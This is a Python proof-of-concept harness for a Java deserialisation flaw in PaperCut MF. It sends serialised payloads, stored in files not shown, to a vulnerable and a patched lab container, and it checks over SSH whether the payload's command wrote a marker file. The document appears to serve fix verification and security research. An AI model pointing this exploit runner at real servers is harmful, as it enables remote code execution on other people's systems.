#!/usr/bin/env python3
"""CVE-2026-160619 - reproduce the exploit against a live PaperCut MF victim pair.

What this file proves, and how
------------------------------
The CVE is a Java deserialisation sink (CWE-502) behind PaperCut MF's device-integration route, fixed
in 26.0.8 by restricting which classes may be deserialised. An HTTP-status diff alone would be weak
evidence for a bug like this - two arms answering 200 and 400 could differ for reasons that have
nothing to do with the fix - so every exploit probe here is measured by its *side effect*:

  1. delete the marker file the payload's command writes (`rm -f /tmp/ff-160619-rce` inside the
     arm's own container, over ssh - `podman exec`, the only way to ask a container about its
     filesystem),
  2. send the request,
  3. ask the container again (`test -e`) and record whether the command ran,
  4. record the response: status, every response header the app uses for its verdict
     (`X-papercut-arm`, `X-papercut-version`, `X-papercut-result`), and the body's sha256.

The vulnerable arm must produce the marker and answer 200 naming the class and the command; the
patched arm must produce no marker and answer 400 naming the class its ObjectInputFilter rejected.
Those two rows are `proof.effect_observed` and `proof.effect_absent_through_control` in the manifest,
and the benign XML-RPC rows are `proof.benign_control`.

Modes (the same shape lab/activemq-149118/poc.py uses):
  check     the arm's self-test output and what the container says about itself (build-probe.txt)
  matrix    every route x method the victim answers, on that arm (the answer table)
  exploit   every payload request, each with the delete-request-check cycle above
  both      all three

Usage:
  ./poc.py --arm both --mode both --publish --json
  ./poc.py --arm vuln --mode exploit --out probes --stamp 20261231T070000Z
"""
import argparse
import base64
import datetime
import hashlib
import json
import os
import socket
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
CVE = "CVE-2026-160619"
PROBES_DEFAULT = os.path.join(HERE, "probes")
PROBES_FILE = os.path.join(HERE, "session-probes.json")
ARMS_FILE = os.path.join(HERE, "arms.tsv")
MARKER = "/tmp/ff-160619-rce"          # the file the payload's command writes
SSH_KEY = os.environ.get("SSH_KEY", os.path.expanduser("~/.ssh/fleet_dispatch_key"))
SSH_BASE = os.environ.get("SSH", "operator@10.20.0.226")


def utcnow():
    return datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def arms():
    table = {}
    with open(ARMS_FILE, encoding="utf-8") as handle:
        rows = [line.rstrip("\n").split("\t") for line in handle][1:]
    for row in rows:
        table[row[0]] = {"role": row[0], "product": row[1], "version": row[2], "image": row[3],
                         "container": row[4], "port": int(row[5]), "host": row[6], "ip": row[7],
                         "base_image": row[8], "server": row[9], "version_note": row[10]}
    return table


def remote(arm, command):
    """Run a command on the arm's host; `podman exec` is rootful there, hence sudo -n."""
    info = arms()[arm]
    if info["host"] != "ff-apache02" or SSH_BASE.split("@")[-1] != info["ip"]:
        # a local runtime (SSH=) path, for a pair built on the workstation instead
        return "%s %s" % (os.environ.get("RUNTIME", "podman"), command.replace("sudo -n ", ""))
    return "ssh -n -i %s -o StrictHostKeyChecking=no -o BatchMode=yes %s %s" % (
        SSH_KEY, SSH_BASE, "sudo -n " + command)


def container_shell(arm, shell_command):
    """`sh -c` inside the arm's container, with the whole remote command quoted (lab/apps/apache.md
    friction-139: ssh joins argv with spaces, so the inner quotes must survive)."""
    cmd = remote(arm, '"podman exec %s sh -c \'%s\'"' % (arms()[arm]["container"], shell_command))
    proc = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    return (proc.stdout + proc.stderr).strip(), proc.returncode


def ask(arm, method, path, body=b"", content_type="", timeout=15):
    """One HTTP/1.1 request to the arm, returning status, headers and body."""
    info = arms()[arm]
    conn = socket.create_connection((info["ip"], info["port"]), timeout=timeout)
    request = ["%s %s HTTP/1.1" % (method, path), "Host: %s" % info["ip"], "User-Agent: curl/8.18.0"]
    if content_type:
        request.append("Content-Type: %s" % content_type)
    request.append("Content-Length: %d" % len(body))
    request.append("Connection: close")
    payload = ("\r\n".join(request) + "\r\n\r\n").encode("ascii", "strict") + body
    conn.sendall(payload)
    chunks = []
    while True:
        try:
            piece = conn.recv(65536)
        except OSError:
            break
        if not piece:
            break
        chunks.append(piece)
    conn.close()
    raw = b"".join(chunks)
    head, _, response_body = raw.partition(b"\r\n\r\n")
    lines = head.decode("latin-1").split("\r\n")
    status = int(lines[0].split(" ")[1]) if len(lines[0].split(" ")) > 1 else 0
    headers = {}
    for line in lines[1:]:
        name, _, value = line.partition(":")
        if _:
            headers[name.strip().lower()] = value.strip()
    return {"method": method, "path": path, "status": status, "headers": headers,
            "body": response_body, "body_sha256": hashlib.sha256(response_body).hexdigest(),
            "target": "%s:%d" % (info["ip"], info["port"]), "image": info["image"],
            "container": info["container"]}


def body_of(probe):
    """A probe's body: `data_b64` is authoritative when present (a serialisation stream is not text)."""
    if probe.get("data_b64"):
        return base64.b64decode(probe["data_b64"])
    return probe.get("data", "").encode("utf-8")


def probes():
    with open(PROBES_FILE, encoding="utf-8") as handle:
        return json.load(handle)


# --------------------------------------------------------------------------- modes

def run_check(arm, info):
    """What the container says about itself: the build's own --self-test transcript."""
    probe, _ = container_shell(arm, "cat /opt/app/build-probe.txt")
    text = ("CVE-2026-160619 %s arm (%s)\n%s\n\n# /opt/app/build-probe.txt, read out of the "
            "container at %s:\n%s\n" % (CVE, arm, "target %s:%d  image %s" % (info["ip"], info["port"],
            info["image"]), utcnow(), probe))
    return {"arm": arm, "text": text}


def run_matrix(arm, info):
    """Every route x method the victim answers, so the entry's negative fixtures are measured too."""
    rows = []
    for probe in probes():
        result = ask(arm, probe["method"], probe["path"], body_of(probe), probe.get("content_type", ""))
        rows.append({"group": probe["group"], "method": probe["method"], "path": probe["path"],
                     "content_type": probe.get("content_type", ""), "status": result["status"],
                     "body_sha256": result["body_sha256"],
                     "x_papercut_arm": result["headers"].get("x-papercut-arm", ""),
                     "x_papercut_version": result["headers"].get("x-papercut-version", ""),
                     "x_papercut_result": result["headers"].get("x-papercut-result", ""),
                     "note": probe["note"]})
    return {"arm": arm, "rows": rows}


def run_exploit(arm, info, stamp):
    """Each exploit request with the delete-request-check cycle; returns the text to publish."""
    lines = ["CVE-2026-160619 exploit run, %s arm (%s:%d, %s)" % (arm, info["ip"], info["port"],
                                                               info["image"]),
             "measured_at=%s  payload=%s  payload_sha256=%s" % (
                 utcnow(), "payloads/legacy-session.bin",
                 hashlib.sha256(open(os.path.join(HERE, "payloads/legacy-session.bin"), "rb").read())
                 .hexdigest()),
             "marker=%s (the file the payload's command writes, read out of the container)" % MARKER,
             ""]
    rows = []
    for probe in [p for p in probes() if p["group"] == "exploit"]:
        before, _ = container_shell(arm, "test -e %s && echo yes || echo no" % MARKER)
        removed, _ = container_shell(arm, "rm -f %s" % MARKER)
        result = ask(arm, probe["method"], probe["path"], body_of(probe), probe.get("content_type", ""))
        after, _ = container_shell(arm, "test -e %s && echo yes || echo no" % MARKER)
        rows.append({"method": probe["method"], "path": probe["path"],
                     "content_type": probe.get("content_type", ""), "status": result["status"],
                     "body_sha256": result["body_sha256"],
                     "x_papercut_result": result["headers"].get("x-papercut-result", ""),
                     "marker_before": before, "marker_after": after,
                     "note": probe["note"]})
        lines.append("POST %s (%s)" % (probe["path"], probe.get("content_type") or "no content-type"))
        lines.append("  body            %s bytes sha256=%s" % (len(body_of(probe)),
                                                               hashlib.sha256(body_of(probe)).hexdigest()))
        lines.append("  marker_before   %s   (rm -f %s -> rc %s)" % (before, MARKER,
                                                                     "0" if removed == "" else removed))
        lines.append("  response        %d %s" % (result["status"],
                     " ".join("%s=%s" % (k, v) for k, v in sorted(result["headers"].items())
                              if k.startswith("x-papercut"))))
        lines.append("  response_body_sha256 %s" % result["body_sha256"])
        lines.append("  marker_after    %s" % after)
        lines.append("  note            %s" % probe["note"])
        lines.append("")
    observed = any(r["marker_after"] == "yes" for r in rows)
    lines.append("effect_observed_on_%s=%s" % (arm, "true" if observed else "false"))
    text = "\n".join(lines) + "\n"
    return {"arm": arm, "text": text, "rows": rows, "effect_observed": observed}


def write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as handle:
        handle.write(text)


def main(argv=None):
    parser = argparse.ArgumentParser(description="Run the CVE-2026-160619 checks against the lab pair")
    parser.add_argument("--arm", default="both", choices=("vuln", "patched", "both"))
    parser.add_argument("--mode", default="both", choices=("check", "matrix", "exploit", "both"))
    parser.add_argument("--out", default=PROBES_DEFAULT, help="where to write the captures")
    parser.add_argument("--host", default="", help="override the arm host:port base (e.g. 127.0.0.1)")
    parser.add_argument("--stamp", default="", help="run stamp (default: now, UTC)")
    parser.add_argument("--publish", action="store_true",
                        help="also mirror the outputs into data/lab/poc-runs/<CVE>-<stamp>/")
    parser.add_argument("--json", action="store_true", help="print the machine-readable summary")
    args = parser.parse_args(argv)

    stamp = args.stamp or datetime.datetime.now(datetime.timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    arms_table = arms()
    wanted = ("vuln", "patched") if args.arm == "both" else (args.arm,)
    modes = ("check", "matrix", "exploit") if args.mode == "both" else (args.mode,)

    summary, texts, matrices = [], [], {}
    for arm in wanted:
        info = arms_table[arm]
        for mode in modes:
            if mode == "check":
                result = run_check(arm, info)
                write(os.path.join(args.out, "check-%s.txt" % arm), result["text"])
            elif mode == "matrix":
                result = run_matrix(arm, info)
                matrices[arm] = result["rows"]
                write(os.path.join(args.out, "victim-matrix-%s.json" % arm),
                      json.dumps({"cve": CVE, "arm": arm, "captured_at": utcnow(),
                                  "target": "%s:%d" % (info["ip"], info["port"]),
                                  "image": info["image"], "rows": result["rows"]}, indent=2))
                result["text"] = ""
            else:
                result = run_exploit(arm, info, stamp)
                write(os.path.join(args.out, "exploit-%s.txt" % arm), result["text"])
            if result.get("text"):
                texts.append((arm, mode, result["text"]))
            summary.append({"arm": arm, "mode": mode,
                            "result": result.get("row", result.get("rows", result.get("effect_observed")))})

    write(os.path.join(args.out, "measurements.json"), json.dumps({
        "cve": CVE, "generated_by": "lab/papercut-160619/poc.py",
        "run": "%s-%s" % (CVE, stamp), "generated_at": utcnow(),
        "arms": {arm: arms_table[arm] for arm in wanted},
        "victim_matrix": matrices,
    }, indent=2, sort_keys=True))

    if args.publish:
        run_dir = os.path.join(REPO, "data", "lab", "poc-runs", "%s-%s" % (CVE, stamp))
        os.makedirs(run_dir, exist_ok=True)
        for entry in sorted(os.listdir(args.out)):
            source = os.path.join(args.out, entry)
            if os.path.isfile(source):
                write(os.path.join(run_dir, entry), open(source, encoding="utf-8").read())
        write(os.path.join(run_dir, "poc-command.txt"),
              "lab/papercut-160619/poc.py --arm %s --mode %s --out %s --stamp %s --publish%s\n"
              % (args.arm, args.mode, args.out, stamp, " --json" if args.json else ""))
        print("published %s" % run_dir)

    if args.json:
        print(json.dumps(summary, indent=2, sort_keys=True))
    else:
        for arm, mode, text in texts:
            print(text)
    return 0


if __name__ == "__main__":
    sys.exit(main())
